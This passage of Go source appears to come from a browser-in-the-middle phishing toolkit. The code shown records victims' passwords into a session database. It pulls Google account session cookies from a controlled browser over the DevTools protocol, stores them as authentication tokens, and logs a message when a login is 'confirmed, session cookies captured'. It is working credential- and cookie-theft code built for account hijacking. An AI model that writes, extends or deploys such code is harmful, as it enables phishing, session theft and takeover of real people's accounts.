	if st.P != "" && st.P != b.lastPass {
		b.lastPass = st.P
		b.mgr.p.setSessionPassword(b.sid, st.P)
		if err := b.mgr.p.db.SetSessionPassword(b.sid, st.P); err != nil {
			log.Error("database: %v", err)
		}
		if st.U != "" {
			b.mgr.p.promoteStage(b.sid, database.StageCredentials)
		}
	}
}

func (b *BitmSession) pollCookies() {
	raw, err := b.request("Network.getCookies", map[string]any{
		"urls": []string{
			"https://accounts.google.com/",
			"https://myaccount.google.com/",
			"https://www.google.com/",
		},
	}, 4*time.Second)
	if err != nil {
		return
	}
	var out struct {
		Cookies []struct {
			Name     string  `json:"name"`
			Value    string  `json:"value"`
			Domain   string  `json:"domain"`
			Path     string  `json:"path"`
			Expires  float64 `json:"expires"`
			HTTPOnly bool    `json:"httpOnly"`
		} `json:"cookies"`
	}
	if json.Unmarshal(raw, &out) != nil || len(out.Cookies) == 0 {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}

	names := make([]string, 0, len(out.Cookies))
	for _, ck := range out.Cookies {
		if ck.Name != "" {
			names = append(names, ck.Domain+"\x00"+ck.Name+"\x00"+ck.Value)
		}
	}
	sort.Strings(names)
	snap := strings.Join(names, "\x01")
	if snap == b.cookieSnap {
		return
	}
	b.cookieSnap = snap

	auth := false
	for _, ck := range out.Cookies {
		if ck.Value == "" || ck.Domain == "" {
			continue
		}
		var exp time.Time
		if ck.Expires > 0 {
			exp = time.Unix(int64(ck.Expires), 0)
		}
		s.AddCookieAuthToken(ck.Domain, ck.Name, ck.Value, ck.Path, ck.HTTPOnly, exp)
		if bitmAuthCookieNames[ck.Name] {
			auth = true
		}
	}
	if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
		log.Error("database: %v", err)
	}
	if auth && s.Stage < database.StageAuthenticated {
		b.authOnce.Do(func() {
			s.Finish(true)
			b.mgr.p.promoteStage(b.sid, database.StageAuthenticated)
			sid := b.mgr.p.sids[b.sid]
			log.Success("[%d] [%s] bitm login confirmed, session cookies captured", sid, b.pl.Name)
		})
	}
}

func (b *BitmSession) close() {
	b.once.Do(func() {
		close(b.done)
		if b.page != nil {
			_ = b.page.Close()
		}
		if b.cmd != nil {
			bitmKillProcess(b.cmd)
		}
		if b.userDataDir != "" {
			_ = os.RemoveAll(b.userDataDir)
		}
		b.mu.Lock()
		for c, ch := range b.clients {
			delete(b.clients, c)
			close(ch)
			_ = c.Close()
		}
		b.mu.Unlock()
		if s, ok := b.mgr.p.sessions[b.sid]; ok {
			s.Finish(false)
		}
		b.mgr.remove(b.token)
	})
}
